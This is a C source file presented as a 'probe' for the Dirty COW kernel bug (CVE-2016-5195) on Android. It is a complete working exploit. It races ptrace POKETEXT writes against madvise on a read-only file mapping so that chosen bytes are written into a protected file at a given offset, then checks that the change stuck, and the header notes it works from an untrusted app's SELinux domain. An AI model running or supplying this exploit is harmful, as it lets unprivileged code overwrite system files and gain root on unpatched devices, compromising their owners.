/*
 * Minimal Dirty COW (CVE-2016-5195) probe for Android x86_64/aarch64.
 * Uses the ptrace(POKETEXT)+madvise(MADV_DONTNEED) race on a read-only
 * private mapping, which works from the untrusted_app SELinux domain
 * (unlike /proc/self/mem write).
 *
 * Usage: dcow_probe <target_file> <offset> <replacement_file>
 * Exit 0 only if a fresh open()+read() of target_file observes the bytes.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/ptrace.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

static volatile int g_stop;
static long g_iters;

struct race_ctx {
    void *addr;
    size_t len;
    const unsigned char *data;
    pid_t child;
};

static unsigned char *g_child_stack;
static void *g_addr;
static size_t g_len;
static const unsigned char *g_data;

static int debuggee(void *unused) {
    (void)unused;
    if (prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0) == -1) _exit(1);
    if (ptrace(PTRACE_TRACEME, 0, NULL, NULL) == -1) _exit(2);
    kill(getpid(), SIGSTOP);
    for (;;) pause();
    return 0;
}

static int ptrace_write(pid_t pid, unsigned char *dst, const unsigned char *src, size_t n) {
    size_t i = 0;
    while (i + sizeof(long) <= n) {
        long v;
        memcpy(&v, src + i, sizeof(v));
        if (ptrace(PTRACE_POKETEXT, pid, dst + i, (void *)v) == -1) return -1;
        i += sizeof(long);
    }
    if (i < n) {
        errno = 0;
        long v = ptrace(PTRACE_PEEKTEXT, pid, dst + i, NULL);
        if (v == -1 && errno) return -1;
        memcpy(&v, src + i, n - i);
        if (ptrace(PTRACE_POKETEXT, pid, dst + i, (void *)v) == -1) return -1;
    }
    return 0;
}

static void *madvise_loop(void *arg) {
    (void)arg;
    while (!g_stop) {
        madvise(g_addr, g_len, MADV_DONTNEED);
        g_iters++;
        sched_yield();
    }
    return NULL;
}

int main(int argc, char **argv) {
    if (argc != 4) {
        fprintf(stderr, "usage: %s <target_file> <offset> <replacement_file>\n", argv[0]);
        return 2;
    }
    const char *target = argv[1];
    long offset = strtol(argv[2], NULL, 0);
    const char *repl = argv[3];

    int rf = open(repl, O_RDONLY);
    if (rf < 0) { perror("open repl"); return 3; }
    struct stat rs;
    if (fstat(rf, &rs)) { perror("fstat repl"); return 3; }
    size_t n = (size_t)rs.st_size;
    if (n == 0 || n > 4096) { fprintf(stderr, "bad repl size\n"); return 3; }
    unsigned char *data = malloc(n);
    if (read(rf, data, n) != (ssize_t)n) { perror("read repl"); return 3; }
    close(rf);

    int tf = open(target, O_RDONLY);
    if (tf < 0) { perror("open target"); return 4; }
    struct stat ts;
    if (fstat(tf, &ts)) { perror("fstat target"); return 4; }
    if (offset < 0 || (off_t)(offset + n) > ts.st_size) { fprintf(stderr, "range outside file\n"); return 4; }
    long page = sysconf(_SC_PAGESIZE);
    off_t map_off = offset & ~(page - 1);
    size_t delta = (size_t)(offset - map_off);
    size_t map_len = ((delta + n + page - 1) / page) * page;
    unsigned char *map = mmap(NULL, map_len, PROT_READ, MAP_PRIVATE, tf, map_off);
    if (map == MAP_FAILED) { perror("mmap"); return 5; }
    close(tf);

    g_addr = map + delta;
    g_len = n;
    g_data = data;

    /* snapshot original content, for diagnostics only */
    unsigned char *orig = malloc(n);
    memcpy(orig, map + delta, n);

    g_child_stack = mmap(NULL, 1 << 16, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_child_stack == MAP_FAILED) { perror("stack"); return 6; }

    pid_t child = clone(debuggee, g_child_stack + (1 << 16) - 16, CLONE_VM | SIGCHLD, NULL);
    if (child < 0) { perror("clone"); return 6; }
    int status;
    if (waitpid(child, &status, __WALL) != child) { perror("waitpid"); return 6; }

    pthread_t th;
    g_stop = 0;
    if (pthread_create(&th, NULL, madvise_loop, NULL)) { perror("pthread"); return 6; }

    int verified = 0;
    struct timespec start, now;
    clock_gettime(CLOCK_MONOTONIC, &start);

    /* verification reader runs in a separate process sharing page cache */
    for (;;) {
        if (ptrace_write(child, (unsigned char *)g_addr, data, n) != 0) {
            perror("ptrace_write");
            break;
        }
        if ((g_iters & 0x3ff) == 0) {
            int vf = open(target, O_RDONLY);
            if (vf >= 0) {
                unsigned char *check = malloc(n);
                if (pread(vf, check, n, offset) == (ssize_t)n && memcmp(check, data, n) == 0) verified = 1;
                free(check);
                close(vf);
            }
            if (verified) break;
            clock_gettime(CLOCK_MONOTONIC, &now);
            if (now.tv_sec - start.tv_sec > 25) break;
        }
    }
    g_stop = 1;
    pthread_join(th, NULL);

    unsigned char *after = malloc(n);
    int ff = open(target, O_RDONLY);
    if (ff >= 0) { pread(ff, after, n, offset); close(ff); }
    printf("dcow_probe target=%s offset=%ld bytes=%zu iterations=%ld verified=%d "
           "changed=%d first_byte_before=%02x first_byte_after=%02x\n",
           target, offset, n, g_iters, verified,
           memcmp(after, orig, n) != 0, orig[0], after[0]);
    fflush(stdout);
    return verified ? 0 : 1;
}
